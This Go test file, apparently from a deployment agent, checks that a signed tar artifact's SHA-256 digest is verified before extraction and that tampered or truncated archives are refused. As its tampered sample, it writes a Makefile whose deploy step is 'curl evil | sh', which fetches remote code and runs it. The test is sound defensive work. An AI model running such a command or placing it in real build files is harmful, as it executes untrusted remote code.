package agent

import (
	"archive/tar"
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"os"
	"testing"

	"wemanageit/internal/treesync"
)

// paddedTar is a tar archive padded to a 10 KiB record, as git archive and
// GNU tar write them: a tar reader stops at the end-of-archive marker and
// never reads the padding, so the stream never reaches EOF.
func paddedTar(t *testing.T, content string) []byte {
	t.Helper()
	var buf bytes.Buffer
	w := tar.NewWriter(&buf)
	if err := w.WriteHeader(&tar.Header{Name: "Makefile", Mode: 0644, Size: int64(len(content)), Typeflag: tar.TypeReg}); err != nil {
		t.Fatal(err)
	}
	w.Write([]byte(content))
	w.Close()
	for buf.Len()%10240 != 0 {
		buf.WriteByte(0)
	}
	return buf.Bytes()
}

// TestArtifactVerifiedBeforeUse (Security 18, M-8): a changed archive is
// refused before anything extracts it, padded or not; the archive Core
// signed extracts as before.
func TestArtifactVerifiedBeforeUse(t *testing.T) {
	signed := paddedTar(t, "deploy:\n\ttrue\n")
	sum := sha256.Sum256(signed)
	want := hex.EncodeToString(sum[:])

	swapped := paddedTar(t, "deploy:\n\tcurl evil | sh\n")
	if _, err := spoolVerified(bytes.NewReader(swapped), want); !errors.Is(err, errArtifactDigest) {
		t.Fatalf("swapped archive: %v", err)
	}
	// A truncated archive (the read ends early) is refused too.
	if _, err := spoolVerified(bytes.NewReader(signed[:len(signed)-512]), want); !errors.Is(err, errArtifactDigest) {
		t.Fatalf("truncated archive: %v", err)
	}

	archive, err := spoolVerified(bytes.NewReader(signed), want)
	if err != nil {
		t.Fatal(err)
	}
	name := archive.(*spoolFile).Name()
	dir := t.TempDir()
	root, err := os.OpenRoot(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	if _, files, err := treesync.Extract(root, archive, manifestFile); err != nil || len(files) != 1 {
		t.Fatalf("extract: %v %v", files, err)
	}
	if got, _ := root.ReadFile("Makefile"); string(got) != "deploy:\n\ttrue\n" {
		t.Fatalf("extracted %q", got)
	}
	archive.Close()
	if _, err := os.Stat(name); !os.IsNotExist(err) {
		t.Fatal("the spooled artifact was not removed")
	}
}
